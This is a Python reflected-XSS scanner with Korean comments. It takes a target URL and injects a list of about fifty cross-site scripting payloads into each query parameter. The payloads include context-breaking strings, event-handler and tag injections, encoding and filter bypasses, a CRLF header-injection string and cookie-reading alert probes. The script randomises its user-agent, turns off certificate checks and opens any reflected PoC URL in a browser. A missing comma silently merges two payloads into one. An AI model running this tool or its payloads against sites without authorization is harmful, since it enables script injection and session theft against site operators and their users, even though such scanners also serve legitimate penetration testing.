import requests
import urllib3
import time
import datetime
import random
import argparse
import colorama
import webbrowser
from colorama import Fore, Style
from urllib.parse import urlparse, parse_qs, urlunparse, unquote, quote

# 초기화 및 SSL 경고 무시
colorama.init(autoreset=True)
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# 색상 설정
WHITE = Fore.WHITE
GHOST_GREY = Style.DIM + Fore.WHITE
NEON_POINT = Fore.LIGHTCYAN_EX + Style.BRIGHT
BRIGHT = Style.BRIGHT
YELLOW = Fore.YELLOW

Unified_Skull_Logo = rf"""
{WHITE}{BRIGHT}          _______
{WHITE}{BRIGHT}         /       \\
{WHITE}{BRIGHT}        |   X   X   |      {NEON_POINT}   __      __  _  _  ____  ____ 
{WHITE}{BRIGHT}        |   ~~_~~   |      {NEON_POINT}  (  )    (  )( )( )/ ___)(  __)
{WHITE}{BRIGHT}         \_   _   _/       {NEON_POINT}   )( __   )(  )  ( \___ \ ) _) 
{WHITE}{BRIGHT}          _| |_| |_        {NEON_POINT}  (__)(__) (__) (_/ (____/(____) {GHOST_GREY}
{WHITE}{BRIGHT}         |_________|
"""

PAYLOADS = [

    r"123'';!--\"<XSS>=&{()}",
    r"'';!--\"&lt;XSS&gt;=&{()}",
    r"\";alert('XSS');//",
    r"'; alert(document.cookie); var foo='",
    r"foo\'; alert(document.cookie);//';",
    
    r"+123'];alert(1);[['",
    r"J%0daVa%0aScR%0diPt%3A%0D/*test*/confirm(1);//",
    r"javaScr%0dipt:confirm(1234)//",
r"%3f%0d%0aLocation:%0d%0aContent-Type:text/html%0d%0aX-XSS-Protection%3a0%0d%0a%0d%0a%3Cdetails/open/ontoggle=confirm(document.domain)%3E"    r"%27;alert(document.domain)//",
    r"%60%3breturn+false%7d%29%3b%7d%29%3balert%60xss%60;%3c%2f%73%63%72%69%70%74%3e",
    r"%60%2balert/**/(1)%2b%60",
    r"data%3atext%2fhtml%3bbase64%2cPHNjcmlwdD5hbGVydCgieHNzIik8L3NjcmlwdD4",
    r"%22onmouseover%3D%22alert%28document.domain%29%26%23x2f%3B/",
    r"/%5D%22)%3balert(document.cookie)%3b//",
    
    # [1] Context Breaking (JS 내부 로직 파괴)
    r'/?";alert(1)//=";',
    r"/']);alert(1);//",
    r'"-confirm`1`-"',
    r"\\'-alert(1)//'",
    r'\\"-confirm`1`//',
    r"';alert(1);//",
    r'\\"}})}})-confirm`1`;({{/*///',
    r'; confirm(1339)//',
    r"')confirm(1339);//",
    r"$eval('x=alert(/Mik/)');}}",
    r'%-alert(1)-%',
    r'{}.")));alert(1)//";',
    r"-(confirm)(document.domain)//",
    r"');alert(1);/*",
    r'\\";alert(\'XSS\');//',
    r"\"-alert(1)-\"",


    # [2] Event Handler & Tag Injection (HTML 주입)
    r"')\"+onMouseOver=alert(1)+onx=(",
    r"'attr='value'onmouseover='alert(1)'",
    r"\"><iNpUt AuTOfOcuS oNfOcUs=confirm(1234)>",
    r"\"><img src=x onError=confirm(1234)>",
    r"\"><details open ontOggle=confirm(1234)>",
    r'<xss onmouseup="alert(1)" style=display:block>test</xss>',
    r'<marquee width=1 loop=1 onfinish=alert(1)>XSS</marquee>',
    r'\"><z3nvz/x="1"/y="2"/z="3"/a="b"/c="d"/OnCoNtEnTvIsIbILItYaUtOsTaTeChAnGe="\u0061lert(0)"/pwn="true"/STYLE="DiSpLaY:BlOcK;CoNtEnT-ViSiBiLiTy:AuTo">',
    r'"onerror=alert(1)"',

    # [3] Advanced Bypass & Legacy
    r'\\";;alert(;XSS\';);//',
    r'\\";;alert(`;XSS`\';);//',
    r"javaScript:prompt(1)",
    r'123\",term:alert(1)//\"',
    r'123";alert`1`;//',
    r"foo\'; alert(123);//';",
    r"';confirm(1234);var a='",
    r"\";confirm(1234);//"
]


def get_dynamic_ua():
    chrome_version = f"{random.randint(140, 150)}.0.{random.randint(1000, 9999)}.{random.randint(10, 99)}"
    return f"Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{chrome_version} Safari/537.36"

def draw_progress_bar(current, total, bar_length=25):
    fraction = current / total
    arrow = int(fraction * bar_length - 1) * "=" + ">"
    padding = int(bar_length - len(arrow)) * " "
    return f"[{arrow}{padding}] {int(fraction * 100)}%"

def scan_reflected_xss(target_url, selected_param=None):
    parsed = urlparse(target_url)
    base_url = urlunparse((parsed.scheme, parsed.netloc, parsed.path, '', '', ''))
    params = parse_qs(parsed.query, keep_blank_values=True)
    
    print(Unified_Skull_Logo)
    print(f"{GHOST_GREY} [*] Target    : {WHITE}{target_url}")
    
    target_params = [selected_param] if selected_param else list(params.keys())
    if not target_params: target_params = ['query']
    
    total_tasks = len(target_params) * len(PAYLOADS)
    task_count = 0

    for param in target_params:
        for payload in PAYLOADS:
            task_count += 1
            current_timestamp = datetime.datetime.now().strftime("%H:%M:%S")
            test_params = {k: v[0] if v else '' for k, v in params.items()}
            test_params[param] = payload
            
            query_parts = [f"{k}={v if '%' in v else quote(v)}" for k, v in test_params.items()]
            scan_url = f"{base_url}?{'&'.join(query_parts)}"
            
            try:
                res = requests.get(scan_url, headers={"User-Agent": get_dynamic_ua()}, verify=False, timeout=7)
                
                if payload in res.text or unquote(payload) in res.text:
                    # 발견 시 정보 출력 (일시정지 없음)
                    print("\r" + " " * 100, end="\r")
                    progress = draw_progress_bar(task_count, total_tasks)
                    print(f"\n\n{WHITE}{BRIGHT} [+] XSS VULNERABILITY FOUND!")
                    print(f"{GHOST_GREY}  • Progress   : {YELLOW}{progress} ({task_count}/{total_tasks})")
                    print(f"{GHOST_GREY}  • Param      : {NEON_POINT}{param}")
                    print(f"{GHOST_GREY}  • Payload    : {NEON_POINT}{payload}")
                    print(f"{GHOST_GREY}  • PoC URL    : {WHITE}{scan_url}")
                    print(f"{GHOST_GREY}{'━'*80}")
                    
                    webbrowser.open(scan_url)
                else:
                    # 실시간 막대 그래프 업데이트
                    bar = draw_progress_bar(task_count, total_tasks)
                    print(f"{GHOST_GREY} {bar} {WHITE}{task_count}/{total_tasks} {GHOST_GREY}| {param} | {payload[:10]}...", end='\r')
            
            except Exception:
                pass
            
            # 빠른 스캔을 위해 지연 시간 최소화
            time.sleep(random.uniform(0.05, 0.15))

    print(f"\n{WHITE}{BRIGHT} [*] SCAN FINISHED")

if __name__ == "__main__":
    parser = argparse.ArgumentParser()
    parser.add_argument("url", help="Target URL")
    parser.add_argument("-p", "--param", help="Target specific parameter", default=None)
    args = parser.parse_args()
    scan_reflected_xss(args.url, args.param)
